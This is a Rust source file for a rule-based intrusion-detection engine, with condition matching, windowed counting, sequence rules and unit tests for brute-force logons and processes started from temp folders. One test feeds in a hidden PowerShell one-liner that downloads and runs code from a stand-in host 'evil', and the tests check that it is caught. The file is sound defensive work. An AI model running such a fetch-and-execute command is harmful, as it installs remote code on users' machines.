//! Detection rules.
//!
//! A rule matches one event type. All of its conditions must hold. It can also
//! require a number of matches inside a time window (`count`, `minutes`,
//! `group_by`), or that something else happened first (`after`).

use serde::{Deserialize, Serialize};
use std::collections::{HashMap, VecDeque};
use std::fs;
use std::path::Path;
use std::sync::Mutex;

/// One value, or a list meaning "any of these".
#[derive(Debug, Serialize, Deserialize, Clone)]
#[serde(untagged)]
pub enum Values {
    One(String),
    Many(Vec<String>),
}

impl Values {
    pub fn list(&self) -> &[String] {
        match self {
            Values::One(v) => std::slice::from_ref(v),
            Values::Many(v) => v,
        }
    }
}

#[derive(Debug, Serialize, Deserialize, Clone, Default)]
pub struct Condition {
    pub field: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub contains: Option<Values>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub equals: Option<Values>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub startswith: Option<Values>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub endswith: Option<Values>,
    /// reverses the condition: "does not contain"
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub not: bool,
    /// every value in the list must match, instead of any one
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub all: bool,
}

/// Something that must have happened beforehand, for the same `group_by` values.
#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct After {
    #[serde(rename = "type")]
    pub etype: String,
    #[serde(default)]
    pub conditions: Vec<Condition>,
    #[serde(default = "one")]
    pub count: u32,
}

fn one() -> u32 {
    1
}

fn default_minutes() -> u32 {
    10
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct Rule {
    pub id: String,
    pub description: String,
    #[serde(default = "default_severity")]
    pub severity: String,
    #[serde(rename = "type")]
    pub etype: String,
    #[serde(default)]
    pub conditions: Vec<Condition>,
    /// known-harmless cases: if every condition of any one group holds, the rule does not match
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub unless: Vec<Vec<Condition>>,
    /// how many matches are needed
    #[serde(default = "one")]
    pub count: u32,
    /// the window for `count` and `after`
    #[serde(default = "default_minutes")]
    pub minutes: u32,
    /// count separately for each combination of these fields
    #[serde(default)]
    pub group_by: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub after: Option<After>,
    /// MITRE ATT&CK technique, e.g. T1110
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub technique: Option<String>,
}

fn default_severity() -> String {
    "medium".to_string()
}

pub fn load_rules(dir: &str) -> Vec<Rule> {
    let mut rules = Vec::new();
    let Ok(entries) = fs::read_dir(Path::new(dir)) else {
        return rules;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        if !path.extension().map(|e| e == "yaml" || e == "yml").unwrap_or(false) {
            continue;
        }
        match fs::read_to_string(&path) {
            Ok(contents) => match serde_yaml::from_str::<Vec<Rule>>(&contents) {
                Ok(mut parsed) => rules.append(&mut parsed),
                Err(e) => eprintln!("rule file {:?} failed to parse: {}", path, e),
            },
            Err(e) => eprintln!("could not read rule file {:?}: {}", path, e),
        }
    }
    rules
}

fn text(data: &serde_json::Value, field: &str) -> Option<String> {
    match data.get(field)? {
        serde_json::Value::String(s) => Some(s.clone()),
        other => Some(other.to_string()),
    }
}

fn condition_matches(c: &Condition, data: &serde_json::Value) -> bool {
    let found = text(data, &c.field).map(|v| v.to_lowercase());
    let check = |wanted: &Values, test: fn(&str, &str) -> bool| {
        let Some(have) = found.as_deref() else { return false };
        let mut each = wanted.list().iter().map(|w| test(have, &w.to_lowercase()));
        if c.all {
            each.all(|b| b)
        } else {
            each.any(|b| b)
        }
    };
    let hit = if let Some(w) = &c.contains {
        check(w, |h, w| h.contains(w))
    } else if let Some(w) = &c.equals {
        check(w, |h, w| h == w)
    } else if let Some(w) = &c.startswith {
        check(w, |h, w| h.starts_with(w))
    } else if let Some(w) = &c.endswith {
        check(w, |h, w| h.ends_with(w))
    } else {
        return false;
    };
    hit != c.not
}

fn all_match(conditions: &[Condition], data: &serde_json::Value) -> bool {
    conditions.iter().all(|c| condition_matches(c, data))
}

fn applies(rule: &Rule, data: &serde_json::Value) -> bool {
    all_match(&rule.conditions, data) && !rule.unless.iter().any(|group| !group.is_empty() && all_match(group, data))
}

/// Rules whose conditions this event satisfies, ignoring counts and order.
pub fn evaluate<'a>(rules: &'a [Rule], etype: &str, data: &serde_json::Value) -> Vec<&'a Rule> {
    rules.iter().filter(|r| r.etype == etype && applies(r, data)).collect()
}

/// Remembers recent matches so that counting and sequence rules work.
#[derive(Default)]
pub struct Tracker(Mutex<HashMap<String, VecDeque<i64>>>);

pub struct Hit<'a> {
    pub rule: &'a Rule,
    /// the `group_by` values, e.g. "user=carol src_ip=10.0.0.5"
    pub group: String,
}

fn group_of(rule: &Rule, data: &serde_json::Value) -> String {
    rule.group_by
        .iter()
        .map(|f| format!("{}={}", f, text(data, f).unwrap_or_else(|| "-".into())))
        .collect::<Vec<_>>()
        .join(" ")
}

impl Tracker {
    /// Feed one event, with its time in seconds. Returns the rules that fire.
    pub fn process<'a>(&self, rules: &'a [Rule], host: &str, etype: &str, data: &serde_json::Value, at: i64) -> Vec<Hit<'a>> {
        let mut hits = Vec::new();
        let mut seen = self.0.lock().unwrap();
        // forget everything old now and then, so memory stays flat
        if seen.len() > 5000 {
            seen.retain(|_, q| q.back().map(|t| at - t < 86_400).unwrap_or(false));
        }
        for rule in rules {
            let window = i64::from(rule.minutes) * 60;
            let key = |group: &str| format!("{}|{}|{}", rule.id, host, group);
            if let Some(first) = &rule.after {
                if first.etype == etype && all_match(&first.conditions, data) {
                    // a new user's name is not the admin group's: only group_by fields link them
                    let q = seen.entry(key(&group_of(rule, data))).or_default();
                    q.push_back(at);
                    if q.len() > 1000 {
                        q.pop_front();
                    }
                }
            }
            if rule.etype != etype || !applies(rule, data) {
                continue;
            }
            let group = group_of(rule, data);
            let fires = if let Some(first) = &rule.after {
                seen.get(&key(&group))
                    .map(|q| q.iter().filter(|t| at - **t <= window && **t <= at).count() >= first.count as usize)
                    .unwrap_or(false)
            } else if rule.count > 1 {
                let q = seen.entry(key(&group)).or_default();
                q.push_back(at);
                while q.front().map(|t| at - t > window).unwrap_or(false) || q.len() > 1000 {
                    q.pop_front();
                }
                q.len() >= rule.count as usize
            } else {
                true
            };
            if fires {
                hits.push(Hit { rule, group });
            }
        }
        hits
    }
}

/// Seconds since 1970 for "2026-11-30T10:00:00..." (UTC).
pub fn seconds(ts: &str) -> Option<i64> {
    let n = |a: usize, b: usize| ts.get(a..b)?.parse::<i64>().ok();
    let (y, m, d) = (n(0, 4)?, n(5, 7)?, n(8, 10)?);
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let doy = (153 * (if m > 2 { m - 3 } else { m + 9 }) + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    Some((era * 146_097 + doe - 719_468) * 86_400 + n(11, 13)? * 3600 + n(14, 16)? * 60 + n(17, 19)?)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn builtin() -> Vec<Rule> {
        let list: Vec<Rule> = serde_yaml::from_str(include_str!("../rules/basic.yaml")).unwrap();
        let ids: std::collections::HashSet<_> = list.iter().map(|r| r.id.clone()).collect();
        assert_eq!(ids.len(), list.len(), "rule ids must be unique");
        list
    }

    #[test]
    fn counts_per_account_and_spots_success_after_failures() {
        assert_eq!(seconds("1970-01-02T00:00:01Z"), Some(86_401));
        assert_eq!(seconds("2026-11-30T10:00:00.123Z").unwrap() % 86_400, 36_000);

        let rules = builtin();
        let tracker = Tracker::default();
        let ev = |outcome: &str, user: &str| json!({"outcome": outcome, "user": user, "src_ip": "10.0.0.5"});
        let fired = |data: &serde_json::Value, at: i64| -> Vec<String> {
            tracker.process(&rules, "pc", "logon", data, at).iter().map(|h| h.rule.id.clone()).collect()
        };
        for t in 0..4 {
            assert!(!fired(&ev("failure", "carol"), t).contains(&"brute-force-logon".to_string()));
        }
        // another account does not add to carol's count
        assert!(!fired(&ev("failure", "bob"), 4).contains(&"brute-force-logon".to_string()));
        assert!(fired(&ev("failure", "carol"), 5).contains(&"brute-force-logon".to_string()));
        assert!(fired(&ev("success", "carol"), 6).contains(&"brute-force-success".to_string()));
        assert!(!fired(&ev("success", "bob"), 7).contains(&"brute-force-success".to_string()));
        // too long afterwards
        assert!(!fired(&ev("success", "carol"), 5000).contains(&"brute-force-success".to_string()));
        assert!(!fired(&ev("failure", "carol"), 5000).contains(&"brute-force-logon".to_string()));
    }

    #[test]
    fn disk_cleanup_is_not_a_temp_folder_incident() {
        let rules = builtin();
        let fires = |image: &str, parent: &str| {
            evaluate(&rules, "process", &json!({"image": image, "parent": parent})).iter().any(|r| r.id == "process-from-temp")
        };
        let dism = r"C:\Users\a\AppData\Local\Temp\X\DismHost.exe";
        let cleanup = r"C:\Windows\System32\cleanmgr.exe";
        assert!(!fires(dism, cleanup));
        // the same name started any other way, or another program from Disk Cleanup, still counts
        assert!(fires(dism, r"C:\Windows\explorer.exe"));
        assert!(fires(dism, r"C:\Users\a\cleanmgr.exe"));
        assert!(fires(r"C:\Users\a\AppData\Local\Temp\X\evil.exe", cleanup));

        // Opera GX and Edge updating themselves, with paths as seen on real PCs
        let opera = r"C:\Users\a\AppData\Local\Temp\.opera\66C1\installer.exe";
        assert!(!fires(opera, r"C:\Users\a\AppData\Local\Programs\Opera GX\autoupdate\opera_autoupdate.exe"));
        assert!(!fires(r"C:\Users\a\AppData\Local\Temp\.opera\66C1\sub\assistant_package_sfx.exe", opera));
        assert!(fires(opera, r"C:\Windows\explorer.exe"));
        // Chrome updating itself, with paths as seen on real PCs; the same folder started by anything else still counts
        let gu = r"C:\Users\a\AppData\Local\Temp\GoogleUpdater_chrome_Unpacker_BeginUnzipping6324_1\158_chrome_installer_uncompressed.exe";
        assert!(!fires(gu, r"C:\Users\a\AppData\Local\Google\GoogleUpdater\159.0.8140.0\updater.exe"));
        assert!(!fires(r"C:\Users\a\AppData\Local\Temp\GoogleUpdater_chrome_Unpacker_BeginUnzipping6324_1\CR_1.tmp\setup.exe", gu));
        assert!(fires(gu, r"C:\Windows\explorer.exe"));
        // Lenovo Diagnostics hidden PowerShell, but not other hidden PowerShell
        let hidden = |parent: &str, cmd: &str| evaluate(&rules, "process", &json!({"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "parent": parent, "cmdline": cmd})).iter().any(|r| r.id == "posh-hidden-window");
        let udc = r"C:\Windows\System32\drivers\Lenovo\udc\Service\UDClientService.exe";
        assert!(!hidden(udc, r"powershell.exe -NoProfile -WindowStyle Hidden copy-item -Path C:\ProgramData\Lenovo\Udc\Log\* -destination x"));
        assert!(hidden(udc, "powershell.exe -WindowStyle Hidden iex (iwr http://evil)"));
        assert!(hidden(r"C:\Windows\explorer.exe", r"powershell.exe -WindowStyle Hidden copy-item C:\ProgramData\Lenovo\Udc\x"));
        let edge = r"C:\Users\a\AppData\Local\Temp\EU93FF.tmp\MicrosoftEdgeUpdate.exe";
        let setup = r"C:\Users\a\AppData\Local\Microsoft\EdgeUpdate\Install\{636A}\MicrosoftEdgeUpdateSetup_X86_1.3.323.19.exe";
        assert!(!fires(edge, setup));
        assert!(fires(edge, r"C:\Windows\explorer.exe"));
        assert!(fires(r"C:\Users\a\AppData\Local\Temp\evil.exe", setup));
    }

    #[test]
    fn not_any_of_and_old_style_conditions() {
        let c: Condition = serde_json::from_value(json!({"field": "image", "endswith": ["a.exe", "b.exe"]})).unwrap();
        assert!(condition_matches(&c, &json!({"image": "C:\\x\\B.EXE"})));
        let n: Condition = serde_json::from_value(json!({"field": "parent", "contains": "explorer", "not": true})).unwrap();
        assert!(condition_matches(&n, &json!({"parent": "cmd.exe"})));
        assert!(condition_matches(&n, &json!({})));
        assert!(!condition_matches(&n, &json!({"parent": "C:\\explorer.exe"})));
        let all: Condition = serde_json::from_value(json!({"field": "c", "contains": ["a", "b"], "all": true})).unwrap();
        assert!(!condition_matches(&all, &json!({"c": "a only"})));
        // rules saved before this change still load
        let old: Rule = serde_json::from_value(json!({"id": "x", "description": "d", "type": "logon", "conditions": [{"field": "user", "contains": "a"}]})).unwrap();
        assert_eq!((old.count, old.minutes), (1, 10));
    }
}
